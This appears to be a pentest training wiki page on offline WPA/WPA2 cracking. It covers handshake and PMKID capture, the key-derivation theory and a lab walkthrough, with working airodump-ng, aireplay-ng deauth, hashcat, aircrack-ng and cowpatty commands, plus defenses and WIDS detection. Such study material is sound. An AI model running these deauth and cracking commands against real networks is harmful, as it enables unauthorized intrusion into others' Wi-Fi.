# Offline WPA Cracking

**Offline WPA/WPA2 cracking is the workflow of capturing a 4-way handshake (or PMKID), then recovering the pre-shared key on your own hardware by testing candidate passphrases against it — no further contact with the target network required.**

## Overview

WPA/WPA2-PSK cannot be brute-forced online because the access point rate-limits and disconnects on repeated failures. Instead, an attacker captures the material exchanged during authentication and moves it **offline**, where candidate passphrases can be tested as fast as the hardware allows. Everything after the capture happens on the attacker's machine.

This note walks the full pipeline end to end: capture the handshake, pick the right cracking tool, choose between a wordlist and a precomputed table, and recover the PSK. It ties together [aircrack-ng](../WEP-Cracking-Techniques/Aircrack-ng.md), [hashcat](Hashcat-WPA-WPA2-Cracking.md), and [cowpatty](Cowpatty.md), and compares their speed so you can choose deliberately.

## Theory

The whole attack rests on the ESSID-salted key derivation:

```text
PMK = PBKDF2(HMAC-SHA1, passphrase, ESSID, 4096 iterations, 256 bits)
PTK = PRF(PMK, ANonce, SNonce, AP MAC, client MAC)
MIC = HMAC(PTK, EAPOL frame)
```

During the [4-way handshake](../WPA-WPA2-Cracking/Four-Way-Handshake-Capture.md) the AP and client exchange the two nonces and MAC addresses, and one EAPOL frame carries a Message Integrity Code (MIC) computed under the PTK. The attacker captures those public values plus the MIC. To crack:

1. Guess a passphrase and derive the PMK for the captured ESSID.
2. Derive the PTK from PMK + the captured nonces and MACs.
3. Compute the MIC and compare it to the captured MIC.
4. A match means the guessed passphrase is the PSK.

Because step 1 (PBKDF2) is deliberately slow, WPA cracking is fundamentally a **rate problem** — the more PMKs per second your hardware computes, the more candidates you can test. The **PMKID attack** is a shortcut that skips the handshake entirely: a single frame from the AP contains an HMAC over the PMK, ESSID, and MACs, crackable the same way without a connected client.

> **Note:** Only the *capture* stage touches the target. Once you hold the handshake or PMKID, every subsequent step is passive computation on your own hardware — the target sees nothing and cannot detect or rate-limit the attack. This is precisely why passphrase entropy, not the AP, is the deciding factor.

## How It Works

1. **Monitor mode.** Put the adapter into monitor mode and lock it to the target channel.
2. **Capture.** Record a full 4-way handshake with [airodump-ng](../Wireless-Reconnaissance-and-Traffic-Analysis/Airodump-ng.md), forcing a client to reconnect with a deauth if needed — or grab a PMKID with `hcxdumptool`. See [handshake capture](../WPA-WPA2-Cracking/Four-Way-Handshake-Capture.md).
3. **Verify.** Confirm the capture holds a complete handshake before spending time on it.
4. **Convert (for hashcat).** Turn the `.cap`/`.pcapng` into the `22000` hash format with `hcxpcapngtool`.
5. **Choose a tool and candidate source** (below), then crack.
6. **Recover the PSK** and validate it against the ESSID.

## Choosing a Tool

| Tool | Backend | Best for | Candidate source |
|------|---------|----------|------------------|
| [aircrack-ng](../WEP-Cracking-Techniques/Aircrack-ng.md) | CPU | Quick lab / exam cracking, no GPU needed | Wordlist (`-w`), or `airolib-ng` DB (`-r`) |
| [hashcat -m 22000](Hashcat-WPA-WPA2-Cracking.md) | GPU | Raw throughput against a fresh handshake, masks, rules | Wordlist, masks, rule-mangled wordlist |
| [cowpatty](Cowpatty.md) | CPU | Precomputed hash-table lookups, dependency-free CPU | Wordlist (`-f`), or `genpmk` table (`-d`) |

Decision guide:

- **Have a GPU and a fresh, unique-SSID handshake?** Use **hashcat -m 22000** — it is far faster than any CPU tool and supports masks and rules for smart candidate generation.
- **On a CPU-only box (lab/exam) with a wordlist?** **aircrack-ng** is simple and effective.
- **Cracking the same ESSID repeatedly, or a common default SSID?** Precompute with `genpmk`/`airolib-ng` and use **cowpatty**/**aircrack-ng** for near-instant lookups — see [table generation](Rainbow-Table-Generation.md).

## Choosing a Candidate Source

- **Wordlist / dictionary attack.** Test a list of likely passphrases. Fast to start, effective against human-chosen keys. Sharpen it with a [targeted wordlist](Custom-Wordlist-Generation.md) and hashcat rules. See [dictionary attacks](../WPA-WPA2-Cracking/Dictionary-Attacks.md).
- **Mask / brute force.** Enumerate a keyspace by pattern (e.g. 8-digit numeric, phone-number formats) with hashcat `-a 3`. Good when you know the passphrase structure.
- **Precomputed PMK table.** Pay PBKDF2 once per ESSID, then look up instantly. Only worthwhile for repeated or default SSIDs; see [PMK precomputation](Rainbow-Tables-and-PMK-Precomputation.md).

## Commands

Capture and verify a handshake:

```bash
# Monitor mode + capture
sudo airmon-ng start wlan0
sudo airodump-ng -c 6 --bssid AA:BB:CC:DD:EE:FF -w capture wlan0mon

# Force a reconnect to elicit the handshake (separate terminal)
sudo aireplay-ng --deauth 5 -a AA:BB:CC:DD:EE:FF wlan0mon

# Confirm a handshake was captured
cowpatty -c -r capture-01.cap
```

Crack with aircrack-ng (CPU, wordlist):

```bash
aircrack-ng -w /usr/share/wordlists/rockyou.txt -e "CorpWiFi" capture-01.cap
```

Crack with hashcat (GPU, 22000 format):

```bash
# Convert the capture to hashcat's WPA format
hcxpcapngtool -o corp.22000 capture-01.pcapng

# Straight wordlist attack
hashcat -m 22000 corp.22000 /usr/share/wordlists/rockyou.txt

# Wordlist + rules
hashcat -m 22000 corp.22000 rockyou.txt -r /usr/share/hashcat/rules/best64.rule

# Mask: 8-digit numeric keyspace
hashcat -m 22000 corp.22000 -a 3 ?d?d?d?d?d?d?d?d
```

Crack with cowpatty (CPU, wordlist or precomputed table):

```bash
# Wordlist
cowpatty -r capture-01.cap -f /usr/share/wordlists/rockyou.txt -s "CorpWiFi"

# Precomputed genpmk table (instant lookups)
cowpatty -r capture-01.cap -d rockyou_corpwifi.hash -s "CorpWiFi"
```

## Example / Lab Walkthrough

Goal: recover the PSK for a lab AP `CorpWiFi` (BSSID `AA:BB:CC:DD:EE:FF`, channel 6) whose key is in `rockyou.txt`.

1. **Enable monitor mode and capture:**

```bash
sudo airmon-ng start wlan0
sudo airodump-ng -c 6 --bssid AA:BB:CC:DD:EE:FF -w corp wlan0mon
```

2. **Force a reconnect** in a second terminal so a client re-runs the handshake:

```bash
sudo aireplay-ng --deauth 5 -a AA:BB:CC:DD:EE:FF wlan0mon
```

Wait for `WPA handshake: AA:BB:CC:DD:EE:FF` in the airodump header.

3. **Verify, then convert for GPU cracking:**

```bash
cowpatty -c -r corp-01.cap
hcxpcapngtool -o corp.22000 corp-01.cap
```

4. **Crack on GPU:**

```bash
hashcat -m 22000 corp.22000 /usr/share/wordlists/rockyou.txt
```

5. **Read the recovered key.** hashcat prints `corp.22000:...:CorpWiFi:Sup3rSecret!`; the trailing field is the PSK. `aircrack-ng` shows `KEY FOUND! [ Sup3rSecret! ]`.

## Speed Comparison

Throughput is measured in PMKs/s (candidate passphrases tested per second). Exact numbers vary wildly by hardware; the **relative order** is what matters.

| Approach | Backend | Relative speed | Notes |
|----------|---------|----------------|-------|
| Precomputed table lookup (cowpatty `-d`, aircrack `-r`) | Disk/CPU | Effectively instant | PBKDF2 already paid; one ESSID only |
| hashcat `-m 22000` | GPU | Highest live rate (100k–1M+/s on a modern GPU) | Rules and masks make candidates smart, not just fast |
| aircrack-ng | CPU | Low (a few k/s per core) | Fine for small/targeted wordlists |
| cowpatty (wordlist) | CPU, single-threaded | Lowest live rate | Its niche is precomputed tables, not live wordlists |

Takeaways:

- **Precomputation wins when it applies** (repeated / default ESSID) because the slow step is already done — but it only serves the one ESSID it was built for.
- **For a fresh, unique-SSID handshake, GPU hashcat is the throughput king.** No CPU tool competes on raw rate.
- **Smart candidates beat brute speed.** A well-built [targeted wordlist](Custom-Wordlist-Generation.md) plus rules often cracks faster than an exhaustive mask, because it tests likely keys first.

## Best Practices

- **Verify the handshake before cracking** (`cowpatty -c` / `aircrack-ng` capture check) — cracking a capture with no complete handshake wastes hours.
- **Match the ESSID exactly** — it is the PBKDF2 salt; case and whitespace matter.
- **Start targeted, then widen.** Try a tailored wordlist and rules first; escalate to broad masks only if needed.
- **Use `--session` / restore points** on long hashcat runs so you can pause and resume.
- **Pick the tool for the hardware.** GPU present → hashcat; CPU-only lab → aircrack-ng or cowpatty; repeated ESSID → precomputed table.

## Security Considerations

- Only capture and crack handshakes for networks you are explicitly authorized to test — doing otherwise is illegal in most jurisdictions.
- **Detection (blue team):** the offline crack itself is invisible, so defenders must catch the *capture* stage. A [WIDS](../Enterprise-Wireless-Security-and-Reporting/Wireless-Intrusion-Detection-Systems.md) can flag the burst of deauthentication/disassociation frames used to force a reconnect, PMKID-solicitation probes from tools like `hcxdumptool`, and rogue monitor-mode adapters. Alert on abnormal deauth volume and on association attempts that never complete a 4-way handshake.
- **Defense — passphrase entropy:** a long, random PSK absent from any wordlist and outside any practical mask cannot be recovered offline. This is the single strongest control.
- **Defense — unique SSID:** a non-default ESSID defeats precomputed tables and forces slow per-target computation.
- **Defense — WPA3-SAE / 802.1X:** SAE (Dragonfly) removes the offline-crackable handshake entirely, and WPA-Enterprise eliminates the shared PSK; both neutralize this whole workflow.
- The **PMKID attack** needs no connected client — disable PMKID/roaming caching on APs that do not need 802.11r if PMKID exposure is a concern.
- **Management-frame protection (802.11w/PMF)** blocks forged deauth frames, denying the fast path to eliciting a handshake and forcing an attacker to wait for a natural reconnect.

## Troubleshooting

| Symptom | Cause / Fix |
|---------|-------------|
| No handshake captured | No client reconnected — deauth an associated client, or wait for one to join |
| `incomplete TKIP or CCMP handshake` | Capture lacks all four EAPOL frames — recapture, or retry cowpatty with `-2` |
| hashcat: "No hashes loaded" | Conversion failed or the pcap had no handshake/PMKID — re-run `hcxpcapngtool` and check its summary |
| Runs to end of wordlist, no key | Passphrase not in the list — try rules, a bigger/targeted list, or a mask |
| aircrack-ng "no valid WPA handshakes" | Wrong BSSID/ESSID or incomplete capture — confirm target and recapture |
| Cracks nothing despite a valid key | ESSID salt mismatch — verify the exact network name passed to `-e`/`-s` |
| Very slow on CPU | Expected for PBKDF2 — move to GPU hashcat, or precompute a table for repeated ESSIDs |

## References

- aircrack-ng: <https://www.aircrack-ng.org/doku.php?id=aircrack-ng>
- hashcat mode 22000 (WPA-PBKDF2-PMKID+EAPOL): <https://hashcat.net/wiki/doku.php?id=cracking_wpawpa2>
- hcxtools / hcxpcapngtool: <https://github.com/ZerBea/hcxtools>
- cowpatty / genpmk (Joshua Wright): <https://github.com/joswr1ght/cowpatty>
- IEEE 802.11i — 4-way handshake and PMK/PTK derivation

## Related
- [Cowpatty & Hash-Table Attacks](Readme.md) — module index
- [Four-Way-Handshake-Capture](../WPA-WPA2-Cracking/Four-Way-Handshake-Capture.md) — captures the material this workflow cracks
- [Hashcat-WPA-WPA2-Cracking](Hashcat-WPA-WPA2-Cracking.md) — the GPU throughput king for fresh handshakes
- [Cowpatty](Cowpatty.md) — CPU cracker and precomputed-table consumer
- [Aircrack-ng](../WEP-Cracking-Techniques/Aircrack-ng.md) — CPU wordlist cracker and airolib-ng database reader
- [Dictionary-Attacks](../WPA-WPA2-Cracking/Dictionary-Attacks.md) — the candidate-list attack at the core of the workflow
- [Custom-Wordlist-Generation](Custom-Wordlist-Generation.md) — build the targeted candidates that crack faster
- [Rainbow-Table-Generation](Rainbow-Table-Generation.md) — precompute PMK tables for repeated ESSIDs
- [Rainbow-Tables-and-PMK-Precomputation](Rainbow-Tables-and-PMK-Precomputation.md) — why precomputation is SSID-bound
- [WPA-and-WPA2-Cracking](../WPA-WPA2-Cracking/WPA-and-WPA2-Cracking.md) — the broader WPA/WPA2 attack context
